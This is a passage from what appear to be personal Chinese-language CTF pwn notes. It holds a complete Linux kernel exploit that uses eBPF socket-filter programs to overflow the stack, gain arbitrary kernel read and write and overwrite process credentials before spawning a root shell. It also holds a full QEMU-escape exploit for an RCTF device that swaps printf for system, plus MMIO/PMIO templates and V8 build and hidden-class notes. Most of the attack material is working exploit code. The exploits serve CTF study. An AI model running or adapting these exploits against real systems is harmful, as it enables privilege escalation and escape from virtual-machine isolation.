        mov r8, [rbp - 0x20]
        mov rbx, [r8]
        mov r13, [r8 - 0x8]


        movabs r15, map_fd[1]


    */

    struct bpf_insn insns[] = {
        BPF_MOV64_REG(BPF_REG_9, BPF_REG_1), //mov r15, rdi
        // Setup map lookup 
        // map_lookup_elem(map_fd,0);
        BPF_LD_MAP_FD(BPF_REG_1, map_fd), // mov rdi, map_fd
        BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0), // *(uint*)(r10-0x4)=0;  mov [rbp-4],0
        BPF_MOV64_REG(BPF_REG_2, BPF_REG_10), //  mov rsi, rbp
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4), // r2 = r10-4  add rsi, -4
        BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_map_lookup_elem), // 调用map_lookup_elem函数 r1=map_fd r2=r10-4 
        BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), // r0 = map_fd[key:0]
        BPF_EXIT_INSN(),


        BPF_MOV64_REG(BPF_REG_8, BPF_REG_0), // 将返回结果赋值给r8 r8 = r0 ; mov r14, rax
        BPF_LDX_MEM(BPF_DW, BPF_REG_4, BPF_REG_8, random_offset), // mov rcx, [r14+random_offset]; r4=*(uint*)(r8+random_offset) 读取一个64bit的值 读取random_data
        
        BPF_ALU64_IMM(BPF_AND, BPF_REG_4, 0x1), // 将r4的值与0x1进行与运算  产生0ro1的差别 verify think 0 buf actual is 1
        
        BPF_ST_MEM(BPF_DW,BPF_REG_10,-8,0xCAFE),
        BPF_ST_MEM(BPF_DW,BPF_REG_10,-16,0xBACA),

        BPF_LD_MAP_FD(BPF_REG_8, map_fd2), 

        //mov [rsp-0x18], r14 r14=map_fd2
        BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_8, -24),

        //mov [rsp-0x20], rbp-8
        BPF_MOV64_REG(BPF_REG_5, BPF_REG_10),
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_5, -8),
        BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_5, -32), //初始化为0


        // Trigger stack overflow
        // skb_load_bytes_relative(r9,0,r10-40,r4,1);
        BPF_MOV64_REG(BPF_REG_1, BPF_REG_9), // rdi = r9 skb
        BPF_MOV64_IMM(BPF_REG_2, 0), // rsi
        BPF_MOV64_REG(BPF_REG_3, BPF_REG_10), // rdx = r10
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_3, -40), // rdx = r10 - 40
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_4, 8), // rcx = r4
        BPF_MOV64_IMM(BPF_REG_5, 1), // r8 = 1
        BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_skb_load_bytes_relative),

        // Verify overflow success and extract leaked kernel address
        BPF_LDX_MEM(BPF_DW, BPF_REG_5, BPF_REG_10, -32), // r5 = *(uint*)(r10-0x20) = r10-8
        BPF_LDX_MEM(BPF_DW, BPF_REG_6, BPF_REG_5, 0), // r6 = *(uint*)(r5)
        BPF_LDX_MEM(BPF_DW, BPF_REG_7, BPF_REG_5, -8), // r7 = *(uint*)(r5-0x8)


        // Setup map lookup 
        BPF_LD_MAP_FD(BPF_REG_9, map_fd2),
        BPF_MAP_GET_ADDR(0, BPF_REG_8),

        //BPF_MAP_GET_ADDR(0, BPF_REG_8),
        BPF_STX_MEM(BPF_DW, BPF_REG_8, BPF_REG_7, 0),
        BPF_MOV64_IMM(BPF_REG_0, 1),
        BPF_EXIT_INSN()

    };

    int prog_fd = bpf_prog_load(BPF_PROG_TYPE_SOCKET_FILTER, insns, sizeof(insns) / sizeof(insns[0]), "");
    printf(bpf_log_buf);
    if (prog_fd < 0)
        log_error("BPF_PROG_LOAD error");

    return prog_fd;

}


int create_read_prog(int map_fd,int map_fd2, unsigned int random_offset) {
    struct bpf_insn insns[] = {
        BPF_MOV64_REG(BPF_REG_9, BPF_REG_1), //mov r15, rdi
        // Setup map lookup 
        // map_lookup_elem(map_fd,0);
        BPF_LD_MAP_FD(BPF_REG_1, map_fd), // mov rdi, map_fd
        BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0), // *(uint*)(r10-0x4)=0;  mov [rbp-4],0
        BPF_MOV64_REG(BPF_REG_2, BPF_REG_10), //  mov rsi, rbp
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4), // r2 = r10-4  add rsi, -4
        BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_map_lookup_elem), // 调用map_lookup_elem函数 r1=map_fd r2=r10-4 
        BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), // r0 = map_fd[key:0]
        BPF_EXIT_INSN(),


        BPF_MOV64_REG(BPF_REG_8, BPF_REG_0), // 将返回结果赋值给r8 r8 = r0 ; mov r14, rax
        BPF_LDX_MEM(BPF_DW, BPF_REG_4, BPF_REG_8, random_offset), // mov rcx, [r14+random_offset]; r4=*(uint*)(r8+random_offset) 读取一个64bit的值 读取random_data
        
        BPF_ALU64_IMM(BPF_AND, BPF_REG_4, 0x1), // 将r4的值与0x1进行与运算  产生0ro1的差别 verify think 0 buf actual is 1
        
        BPF_ST_MEM(BPF_DW,BPF_REG_10,-8,0xCAFE),
        BPF_ST_MEM(BPF_DW,BPF_REG_10,-16,0xBACA),

        BPF_LD_MAP_FD(BPF_REG_8, map_fd2), 

        //mov [rsp-0x18], r14 r14=map_fd2
        BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_8, -24),

        //mov [rsp-0x20], rbp-8
        BPF_MOV64_REG(BPF_REG_5, BPF_REG_10),
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_5, -8),
        BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_5, -32), //初始化为0


        // Trigger stack overflow
        // skb_load_bytes_relative(r9,0,r10-40,r4,1);
        BPF_MOV64_REG(BPF_REG_1, BPF_REG_9), // rdi = r9 skb
        BPF_MOV64_IMM(BPF_REG_2, 0), // rsi
        BPF_MOV64_REG(BPF_REG_3, BPF_REG_10), // rdx = r10
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_3, -40), // rdx = r10 - 40
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_4, 1), // rcx = r4
        BPF_ALU64_IMM(BPF_MUL, BPF_REG_4, 8), //
        BPF_MOV64_IMM(BPF_REG_5, 1), // r8 = 1
        BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_skb_load_bytes_relative),

        // Verify overflow success and extract leaked kernel address
        BPF_LDX_MEM(BPF_DW, BPF_REG_5, BPF_REG_10, -32), // r5 = *(uint*)(r10-0x20) = r10-8
        BPF_LDX_MEM(BPF_DW, BPF_REG_6, BPF_REG_5, 0), // r6 = *(uint*)(r5)


        // Setup map lookup 
        BPF_LD_MAP_FD(BPF_REG_9, map_fd2),
        BPF_MAP_GET_ADDR(0, BPF_REG_8),

        //BPF_MAP_GET_ADDR(0, BPF_REG_8),
        BPF_STX_MEM(BPF_DW, BPF_REG_8, BPF_REG_6, 0),
        BPF_MOV64_IMM(BPF_REG_0, 1),
        BPF_EXIT_INSN()


    };

    int prog_fd = bpf_prog_load(BPF_PROG_TYPE_SOCKET_FILTER, insns, sizeof(insns) / sizeof(insns[0]), "");
    printf(bpf_log_buf);
    if (prog_fd < 0)
        log_error("BPF_PROG_LOAD error");

    return prog_fd;

}

int create_write_prog(int map_fd,int map_fd2, unsigned int random_offset, uint64_t write_value) {
    uint32_t lower_half_write = (uint32_t)(write_value & 0x00000000FFFFFFFF);
    uint32_t upper_half_write = (uint32_t)((write_value & 0xFFFFFFFF00000000)>>32);

    struct bpf_insn insns[] = {
        BPF_MOV64_REG(BPF_REG_9, BPF_REG_1), //mov r15, rdi
        // Setup map lookup 
        // map_lookup_elem(map_fd,0);
        BPF_LD_MAP_FD(BPF_REG_1, map_fd), // mov rdi, map_fd
        BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0), // *(uint*)(r10-0x4)=0;  mov [rbp-4],0
        BPF_MOV64_REG(BPF_REG_2, BPF_REG_10), //  mov rsi, rbp
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4), // r2 = r10-4  add rsi, -4
        BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_map_lookup_elem), // 调用map_lookup_elem函数 r1=map_fd r2=r10-4 
        BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), // r0 = map_fd[key:0]
        BPF_EXIT_INSN(),


        BPF_MOV64_REG(BPF_REG_8, BPF_REG_0), // 将返回结果赋值给r8 r8 = r0 ; mov r14, rax
        BPF_LDX_MEM(BPF_DW, BPF_REG_4, BPF_REG_8, random_offset), // mov rcx, [r14+random_offset]; r4=*(uint*)(r8+random_offset) 读取一个64bit的值 读取random_data
        
        BPF_ALU64_IMM(BPF_AND, BPF_REG_4, 0x1), // 将r4的值与0x1进行与运算  产生0ro1的差别 verify think 0 buf actual is 1
        
        BPF_ST_MEM(BPF_DW,BPF_REG_10,-8,0xCAFE),
        BPF_ST_MEM(BPF_DW,BPF_REG_10,-16,0xBACA),

        BPF_LD_MAP_FD(BPF_REG_8, map_fd2), 

        //mov [rsp-0x18], r14 r14=map_fd2
        BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_8, -24),

        //mov [rsp-0x20], rbp-8
        BPF_MOV64_REG(BPF_REG_5, BPF_REG_10),
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_5, -8),
        BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_5, -32), //初始化为0


        // Trigger stack overflow
        // skb_load_bytes_relative(r9,0,r10-40,r4,1);
        BPF_MOV64_REG(BPF_REG_1, BPF_REG_9), // rdi = r9 skb
        BPF_MOV64_IMM(BPF_REG_2, 0), // rsi
        BPF_MOV64_REG(BPF_REG_3, BPF_REG_10), // rdx = r10
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_3, -40), // rdx = r10 - 40
        BPF_ALU64_IMM(BPF_ADD, BPF_REG_4, 1), // rcx = r4
        BPF_ALU64_IMM(BPF_MUL, BPF_REG_4, 8), //
        BPF_MOV64_IMM(BPF_REG_5, 1), // r8 = 1
        BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_skb_load_bytes_relative),

        // Verify overflow success and extract leaked kernel address
        BPF_LDX_MEM(BPF_DW, BPF_REG_5, BPF_REG_10, -32), // r5 = *(uint*)(r10-0x20) = r10-8

        BPF_ALU64_IMM(BPF_MOV, BPF_REG_3, upper_half_write),
        BPF_ALU64_IMM(BPF_LSH, /*dst=*/BPF_REG_3, /*imm=*/32),
        BPF_ALU64_IMM(BPF_ADD, /*dst=*/BPF_REG_3, /*imm=*/lower_half_write),

        BPF_STX_MEM(BPF_DW, BPF_REG_5, BPF_REG_3, 0), 

        // Setup map lookup 
        BPF_MOV64_IMM(BPF_REG_0, 1),
        BPF_EXIT_INSN()


    };

    int prog_fd = bpf_prog_load(BPF_PROG_TYPE_SOCKET_FILTER, insns, sizeof(insns) / sizeof(insns[0]), "");
    printf(bpf_log_buf);
    if (prog_fd < 0)
        log_error("BPF_PROG_LOAD error");

    return prog_fd;



}


char data_buf[0xe80];
void bpf_test_run(unsigned int prog_fd,char * data_buf_in,unsigned int size_in,char *data_buf_out,unsigned int size_out) {
    //size <= 0xe80
    union bpf_attr attr = {
        .test.prog_fd = prog_fd,
        .test.data_in = (uint64_t)data_buf_in,
        .test.data_size_in = size_in ,
        .test.data_out =(uint64_t)data_buf_out,
        .test.data_size_out = size_out,  

    };

    int ret_val =  bpf(BPF_PROG_TEST_RUN, &attr);
    if ( ret_val < 0) {
        perror("BPF_PROG_TEST_RUN");
    }
}


uint64_t arbitrary_read_from_address(int map_fd, uint64_t target_addr){

    
    char tmpbuf[0x1000];
    memset(tmpbuf, '\x00', 0x100);
    *(uint64_t *)(tmpbuf + 0x4e - 0x40) = 0xaaaaaaaaaaaaaaaa; 
    *(uint64_t *)(tmpbuf + 0x4e + 0x8 - 0x40) = target_addr; 
    bpf_test_run(read_prog, tmpbuf,0x100, tmpbuf,0x100);
    
    
    int key = 0;
    memset(tmpbuf, '\x00',0x10);
    bpf_map_lookup_elem(map_fd, &key, tmpbuf);
    return *(uint64_t *)(tmpbuf);

}

uint64_t arbitrary_write_to_address(int map_fd, uint64_t target_addr){

    
    char tmpbuf[0x1000];
    memset(tmpbuf, '\x00', 0x100);
    *(uint64_t *)(tmpbuf + 0x4e - 0x40) = 0xaaaaaaaaaaaaaaaa; 
    *(uint64_t *)(tmpbuf + 0x4e + 0x8 - 0x40) = target_addr; 
    bpf_test_run(write_prog, tmpbuf,0x100, tmpbuf,0x100);
    
    
    int key = 0;
    memset(tmpbuf, '\x00',0x10);
    bpf_map_lookup_elem(map_fd, &key, tmpbuf);
    return *(uint64_t *)(tmpbuf);

}



/*
bpf_prog_test_run(prog_fd, 0, data_buf, 1024, data_buf, &size_out, &ret, NULL)
当 size > 0x2000 时 kmalloc 会触发 ___kmalloc_large_node 然后直接向 buddy system 申请对应 order 的页面
*/
//tel 0xffffffffc0203710


struct AAA{
    int rand_size;
    int rand_offset;
    int rand_value;
};

struct AAA aaa;

size_t get_random_bytes;


uint64_t map_fd_addr[3];
uint64_t array_map_ops;
int pipe_fd[0x400][2];
uint64_t leak_addr;
uint64_t pipefifo_fops;
uint64_t kernel_base;
uint64_t target_pipe_buf_addr;
int main() { 

    struct rlimit rl;

    rl.rlim_cur = 4096;
    rl.rlim_max = 4096;
    if(setrlimit(RLIMIT_NOFILE, &rl)<0){
        log_error("setrlimit failed!\n");
    }

    bind_core(0);

    dev_fd = open("/dev/arandom", O_RDWR);
    memset(buf,0,0x1000);
    ioctl_read(&aaa);
    printf("rand_offset: 0x%llx\n",aaa.rand_offset);
    printf("rand_size: 0x%llx\n",aaa.rand_size);
    printf("rand_value: 0x%llx\n",aaa.rand_value);

    printf("rand_value &= 0x1 : %llx\n",(aaa.rand_value & 0x1));
    if((aaa.rand_value & 0x1) != 1){
        log_error("rand_value & 0x1 != 1, cannot exploit\n");
        exit(1337);
    }

    ioctl_alloc();
    ioctl_free();

    map_fd[0] = bpf_map_create(BPF_MAP_TYPE_ARRAY,4,aaa.rand_size-0x100-0x40,1,BPF_F_RDONLY_PROG);//0xffff888005234000

    map_fd[1] = bpf_map_create(BPF_MAP_TYPE_ARRAY,4,0x1000,1,0);//0xffff8880050fe000
    map_fd[2] = bpf_map_create(BPF_MAP_TYPE_ARRAY,4,0x200,1,0);//0xffff88800526f800
    
    if(bpf_map_freeze(map_fd[0])<0){
        log_error("bpf_map_freeze failed\n");
    }

    prog_fd = create_stack_overflow_prog(map_fd[0],map_fd[1],aaa.rand_offset-0x100);
    read_prog = create_read_prog(map_fd[0],map_fd[1],aaa.rand_offset-0x100);
    write_prog = create_write_prog(map_fd[0],map_fd[1],aaa.rand_offset-0x100, 0);
    debug();
    
    /*
        leak map_fd[1] address
    */
    ioctl(dev_fd, 0x1003);
    memset(data_buf, '\x48', 0x100);
    bpf_test_run(prog_fd,data_buf,0x100, data_buf, 0x100);

    
    int key = 0;
    char tmpbuf[0x1000];
    memset(tmpbuf, '\x00',0x10);
    bpf_map_lookup_elem(map_fd[1], &key, tmpbuf);
    binary_dump("tmpbuf", tmpbuf, 0x10);

    map_fd_addr[1] = *(uint64_t *)(tmpbuf);
    printf("map_fd[1] addr: 0x%lx\n",map_fd_addr[1]);


    /*
        try to aar
    */
    
    array_map_ops = arbitrary_read_from_address(map_fd[1], map_fd_addr[1]);
    printf("array_map_ops addr: 0x%lx\n",array_map_ops);

    kernel_base = array_map_ops - 0x12219e0 ;
    printf("kernel_base addr: 0x%lx\n",kernel_base);


    debug();
    /*
        try to aaw
    */
    

    prctl(PR_SET_NAME, "a1tea1te");
    int uid = getuid();
    int gid = getgid();
    debug();
    for(int i = 0 ; ; i++){
        printf("leak try: 0x%llx\n",map_fd_addr[1]-i*0x10+0x8);
        leak_addr = arbitrary_read_from_address(map_fd[1], map_fd_addr[1]-i*0x10+0x8);
        if(leak_addr == 0x6574316165743161)
        {
            target_pipe_buf_addr = map_fd_addr[1]-i*0x10+0x8;
            printf("found target_pipe_buf_addr addr: 0x%lx\n",target_pipe_buf_addr);
            break;
        }
    
    }

    uint64_t current_cred_addr = arbitrary_read_from_address(map_fd[1], target_pipe_buf_addr - 0x10);
    printf("current_cred addr: 0x%lx\n",current_cred_addr);
    printf("current uid: %d\n",uid);
    printf("current gid: %d\n",gid);
    debug();
    //offset : 1840 
    arbitrary_write_to_address(map_fd[1], current_cred_addr+8);
    arbitrary_write_to_address(map_fd[1], current_cred_addr+0x10);
    arbitrary_write_to_address(map_fd[1], current_cred_addr+0x18);
    arbitrary_write_to_address(map_fd[1], current_cred_addr+0x20);
    system("/bin/sh");
    debug();


}
```







# qemu 逃逸

参考：[[VMPwn\] 老头初探 QEMU 逃逸 🐱 ネコのメモ帳](https://nova.gal/blog/2025/05/06/[VMPwn]-老头初探-QEMU-逃逸)





一般是针对qemu 源码进行修改后，添加了自己的 pci 设备。最后要达到的效果是让 qemu 程序执行 `system("/bin/sh")` ，或者 orw 实现读flag

查看 pci 设备的方式：

```shell
lspci
```





动调方式：

`ps -aux` 找到启动 qemu 的进程，然后 `gdb --pid qemu_pid` 然后就能动调了







有两种交互方式

##  mmio

kernel 访问 mmio 的方式

```c
#include <linux/io.h>
#include <linux/ioport.h>

void __iomem *addr;
unsigned int val;

// 1. 申请资源
if (!request_mem_region(ioaddr, iomemsize, "my_device")) {
    return -EBUSY;  // 资源已被占用
}

// 2. 映射物理地址
addr = ioremap(ioaddr, iomemsize);
if (!addr) {
    release_mem_region(ioaddr, iomemsize);
    return -ENOMEM;
}

// 3. 读写操作
val = readl(addr);          // 读取 32 位
writel(val + 1, addr);      // 写入 32 位

// 4. 清理
iounmap(addr);
release_mem_region(ioaddr, iomemsize);
```

用户态访问mmio

```c
#include <assert.h>
#include <fcntl.h>
#include <inttypes.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <unistd.h>
#include<sys/io.h>
unsigned char* mmio_mem;

void die(const char* msg)
{
    perror(msg);
    exit(-1);
}

void mmio_write(uint32_t addr, uint32_t value)
{
    *((uint32_t*)(mmio_mem + addr)) = value;
}

uint32_t mmio_read(uint32_t addr)
{
    return *((uint32_t*)(mmio_mem + addr));
}

int main(int argc, char *argv[])
{

    // Open and map I/O memory for the strng device
    int mmio_fd = open("/sys/devices/pci0000:00/0000:00:04.0/resource0", O_RDWR | O_SYNC);
    if (mmio_fd == -1)
        die("mmio_fd open failed");

    mmio_mem = mmap(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, mmio_fd, 0);
    if (mmio_mem == MAP_FAILED)
        die("mmap mmio_mem failed");

    printf("mmio_mem @ %p\n", mmio_mem);

    mmio_read(0x1f0000);
    mmio_write(0x128, 1337);

}
```



## pmio

```c
#include <sys/io.h>
uint32_t pmio_base = 0xc050;

uint32_t pmio_write(uint32_t addr, uint32_t value)
{
    outl(value,addr);
}

uint32_t pmio_read(uint32_t addr)
{
    return (uint32_t)inl(addr);
}

int main(int argc, char *argv[])
{

    // Open and map I/O memory for the strng device
    if (iopl(3) !=0 )
        die("I/O permission is not enough");
        pmio_write(pmio_base+0,0);
    pmio_write(pmio_base+4,1);

}
```







## 例题：

### 2025-11-rctf bbox

先触发 gift ，将 printf 地址写入block 的下面。 

![img](E:\PWN\assets\1763447884746-4.png)

virtsec_execute_command的case 6 会让两个block 合并，会增大 block 的size，从而导致越界读

![img](E:\PWN\assets\1763447884718-1.png)

![img](E:\PWN\assets\1763447884718-2.png)

泄露完libc之后开始找越界写。从而覆盖printf 为system 

如果size大于0x1010 之后，会导致memcpy 的size很大，从而导致程序崩溃

所以只能通过合并的功能覆盖printf

![img](E:\PWN\assets\1763447884718-3.png)

动调时发现下面代码会将 block0 的值覆盖 printf 的地址，所以先将 block 重置，然后利用下面代码覆盖printf。最后触发 gift

```C
    virtsec_merge_blocks(&dev, 0, 1);
    virtsec_merge_blocks(&dev, block_a, block_b);
    virtsec_merge_blocks(&dev, block_a, 0);
```

不知道为啥本地跑到时候会卡交互，docker就能成功getshell。然后直接打远程了。

```C
#include <assert.h>
#include <fcntl.h>
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#define BAR_SIZE 0x2000
#define DATA_BASE 0x1000
#define BLOCK_STRIDE 0x10
#define BLOCK_COUNT 16

#define REG_STATUS 0x08
#define REG_CMD 0x0C
#define REG_BLOCK_SIZE 0x10
#define SET_BLOCK_ID 0x14
#define SET_BLOCK_SIZE 0x18
#define REG_BLOCKB_ID 0x1C
#define CHO_MERGE_INDEX1 0x30
#define CHO_MERGE_INDEX2 0x34
#define REG_GIFT 0x38

#define DEFAULT_RESOURCE "/sys/bus/pci/devices/0000:00:04.0/resource0"

#define PRINTF_OFFSET 0x606F0
#define SYSTEM_OFFSET 0x50D70
#define BINSH_OFFSET 0x1D8678

/*
    remote
*/
// #define PRINTF_OFFSET  0x0606F0
// #define SYSTEM_OFFSET  0x50D70
// #define BINSH_OFFSET 0x1D8678

struct virtsec {
    int fd;
    uint8_t *bar;
};

static uint32_t cmd_allocate = 2;
static uint32_t cmd_merge = 4;

static void fatal(const char *msg) {
    perror(msg);
    exit(EXIT_FAILURE);
}


static void virtsec_open(struct virtsec *dev, const char *path) {
    dev->fd = open(path, O_RDWR | O_SYNC);
    if (dev->fd < 0) {
        fatal("open resource");
    }
    dev->bar = mmap(NULL, BAR_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, dev->fd, 0);
    if (dev->bar == MAP_FAILED) {
        fatal("mmap resource");
    }
}

static void virtsec_close(struct virtsec *dev) {
    if (dev->bar && dev->bar != MAP_FAILED) {
        munmap(dev->bar, BAR_SIZE);
    }
    if (dev->fd >= 0) {
        close(dev->fd);
    }
}

static inline uint32_t virtsec_read32(struct virtsec *dev, uint32_t offset) {
    return *(volatile uint32_t *)(dev->bar + offset);
}

static inline void virtsec_write32(struct virtsec *dev, uint32_t offset, uint32_t value) {
    *(volatile uint32_t *)(dev->bar + offset) = value;
}

static inline void virtsec_write64(struct virtsec *dev, uint32_t off, uint64_t val) {
    *(volatile uint64_t *)(dev->bar + off) = val;
}

static void virtsec_exec_cmd(struct virtsec *dev, uint32_t cmd) {
    virtsec_write32(dev, REG_CMD, cmd);
}

static inline uint8_t *virtsec_block_ptr(struct virtsec *dev, uint32_t block_id, uint32_t offset) {
    if (block_id >= BLOCK_COUNT) {
        fprintf(stderr, "[!] Invalid block id %u\n", block_id);
        exit(EXIT_FAILURE);
    }
    if (offset >= BLOCK_STRIDE * 2) {
        fprintf(stderr, "[!] Block offset 0x%x out of supported range\n", offset);
        exit(EXIT_FAILURE);
    }
    return dev->bar + DATA_BASE + block_id * BLOCK_STRIDE + offset;
}

static void virtsec_select_block(struct virtsec *dev, uint32_t block_id) {
    virtsec_write32(dev, SET_BLOCK_ID, block_id);
}

static void virtsec_allocate_block(struct virtsec *dev, uint32_t block_id, uint32_t size) {
    virtsec_select_block(dev, block_id);
    virtsec_write32(dev, SET_BLOCK_SIZE, size);
    virtsec_exec_cmd(dev, cmd_allocate);
}

static void virtsec_merge_blocks(struct virtsec *dev, uint32_t block_a, uint32_t block_b) {
    virtsec_write32(dev, CHO_MERGE_INDEX1, block_a);
    virtsec_write32(dev, CHO_MERGE_INDEX2, block_b);
    virtsec_exec_cmd(dev, cmd_merge);
}

static void virtsec_write_block(struct virtsec *dev, uint32_t block_id, uint32_t offset, const void *buf, size_t len) {
    uint8_t *dst = virtsec_block_ptr(dev, block_id, offset);
    memcpy(dst, buf, len);
}

static void virtsec_read_block(struct virtsec *dev, uint32_t block_id, uint32_t offset, void *buf, size_t len) {
    const uint8_t *src = virtsec_block_ptr(dev, block_id, offset);
    memcpy(buf, src, len);
}

static void virtsec_trigger_gift(struct virtsec *dev) {
    virtsec_write32(dev, REG_GIFT, 1);
}


void debug(){
    puts("debug");
    getchar();
}

int main(int argc, char **argv) {
    const char *resource_path = DEFAULT_RESOURCE;
    uint32_t block_a = 14;
    uint32_t block_b = 15;

    struct virtsec dev = {.fd = -1, .bar = NULL};
    virtsec_open(&dev, resource_path);

    printf("[*] Priming gift callback once\n");
    virtsec_trigger_gift(&dev);
    printf("[*] Allocating %u blocks (size 0x%x)\n", BLOCK_COUNT, BLOCK_STRIDE);
    for (uint32_t i = 0; i < BLOCK_COUNT; ++i) {
        virtsec_allocate_block(&dev, i, BLOCK_STRIDE);
        virtsec_write32(&dev, 0x1000,  (uint64_t)(0xdeadbeef)+i);
    }

    debug();
    printf("[*] Merging block %u with block %u\n", block_a, block_b);
    virtsec_merge_blocks(&dev, 3, 2);

    virtsec_merge_blocks(&dev, 2, 1);

    virtsec_merge_blocks(&dev, block_a, 1);

    virtsec_select_block(&dev, block_a);
    uint32_t low  = virtsec_read32(&dev, 0x1020);
    printf("[+] low=0x%08x\n", low);

    virtsec_select_block(&dev, block_a);
    uint32_t high  = virtsec_read32(&dev, 0x1024);
    printf("[+] high=0x%08x\n", high);

    uint64_t printf_ptr = ((uint64_t)high << 32) | low;
    printf("[+] printf: 0x%016lx\n", printf_ptr);

    uint64_t system_ptr = printf_ptr - PRINTF_OFFSET + SYSTEM_OFFSET;
    uint64_t binsh_ptr = printf_ptr - PRINTF_OFFSET + BINSH_OFFSET;
    printf("[+] system: 0x%016lx\n", system_ptr);
    printf("[+] /bin/sh: 0x%016lx\n", binsh_ptr);

    virtsec_exec_cmd(&dev,6);

    printf("[*] Allocating %u blocks (size 0x%x)\n", BLOCK_COUNT, BLOCK_STRIDE);
    for (uint32_t i = 0; i < BLOCK_COUNT; ++i) {
        virtsec_allocate_block(&dev, i, BLOCK_STRIDE);
        virtsec_write32(&dev, 0x1000,  (uint64_t)(printf_ptr - PRINTF_OFFSET + SYSTEM_OFFSET));
        virtsec_write32(&dev, 0x1004,  (uint64_t)(printf_ptr - PRINTF_OFFSET + SYSTEM_OFFSET)>>32);
        virtsec_write32(&dev, 0x1008,  (uint64_t)(printf_ptr - PRINTF_OFFSET + BINSH_OFFSET)); 
        virtsec_write32(&dev, 0x100c,  (uint64_t)(printf_ptr - PRINTF_OFFSET + BINSH_OFFSET)>>32);
    }
    virtsec_merge_blocks(&dev, 0, 1);
    virtsec_merge_blocks(&dev, block_a, block_b);
    virtsec_merge_blocks(&dev, block_a, 0);
    debug();    
    virtsec_trigger_gift(&dev);

    return 0;   
}
```









# v8

## 环境配置

编译环境：[【V8】V8研究环境搭建 | Loora1N's Blog | 鹭雨](https://loora1n.github.io/2024/07/24/【V8】V8研究环境搭建/)



编译对应版本的脚本：

```sh
#!/bin/bash

VER=$1
PATCH_FILE=$2
NAME=${3:-$VER}

if [ -z "$VER" ]; then
    echo "Usage: $0 <commit_hash> <patch_file> [build_name]"
    exit 1
fi

cd /home/a1te/pwn/v8/tool/v8/ || { echo "Failed to change directory"; exit 1; }

git reset --hard "$VER" || { echo "Failed to reset to commit $VER"; exit 1; }

gclient sync -D || { echo "Failed to sync dependencies"; exit 1; }

if [ -n "$PATCH_FILE" ]; then
    if [ -f "$PATCH_FILE" ]; then
        git apply "$PATCH_FILE" || { echo "Failed to apply patch $PATCH_FILE"; exit 1; }
    else
        echo "Patch file $PATCH_FILE not found"
        exit 1
    fi
fi

gn gen out/x64_$NAME.release --args='is_component_build = false is_debug = false target_cpu = "x64" v8_enable_sandbox = false v8_enable_backtrace = true v8_enable_disassembler = true v8_enable_object_print = true dcheck_always_on = false use_goma = false v8_code_pointer_sandboxing = false' || { echo "Failed to generate build configuration"; exit 1; }

ninja -j8 -l8 -C out/x64_$NAME.release d8 || { echo "Build failed"; exit 1; }

echo "Build completed successfully"
```



用法：

commit_hash 是必须的

````
./build.sh [commit_hash] [patch file] [build_name]
````



这是由于类似`%DebugPrint(a);`这样的代码，原生引擎无法直接解析，需要加入参数`--allow-natives-syntax`，运行结果如下：

```shell
r --allow-natives-syntax test.js
```







## knowledge

### 编译器种类

内部大致分为四个编译器：

旧的 baseline 编译器：`Full-Codegen`

旧的优化编译器：`Crankshaft`

新的优化编译器：`TurboFan`

新的 baseline 编译器： `Ignition`



2018年后 `Full-Codegen` 和 `Crankshaft` 已经被从 v8 移除





### Hidden Class

1. 每个 `property`(对象的结构信息) 的值都以数组的形式进行管理

2. 通过偏移值访问数组里的值

   ![img](E:\PWN\assets\2018-05-07-123753.png)

偏移和值被分开管理

将属性名称和偏移量的依赖关系保留给另一个类（Map类）

这个 Map 类被称做 Hidden Class

![img](E:\PWN\assets\2018-05-07-124009.png)



#### map生成

![img](E:\PWN\assets\2018-05-07-124545.png)



1. 创建 object 的时刻（还没有 property 时，也就是还没赋值时），obj1 内部指向 `Map：C0`
2. 创建一个没有 property 的map，type + offset 管理，通常被称作 C0





![img](E:\PWN\assets\2018-05-07-125133.png)

1. 当添加 obj1.x 的时候，改变 obj1 内部指向 C1

2. 通过向 C0 添加 x 的 offset 信息来创建新的 `map：C1` （map也有类型信息）

3. 在 C0 中添加转换条件：

   Map：C0

   条件：当 x 加入时转移到 C1

当访问obj1.x的值时，跟踪obj1所持有的指针，并引用C1以获取“x的偏移量为0”的信息。之后，通过访问obj 1的偏移量0处的值，可以高速的获得x的值。

.



![img](E:\PWN\assets\2018-05-07-130350.png)

1. 当添加 obj1.y 的时候，obj1 在内部更改为指向 C2

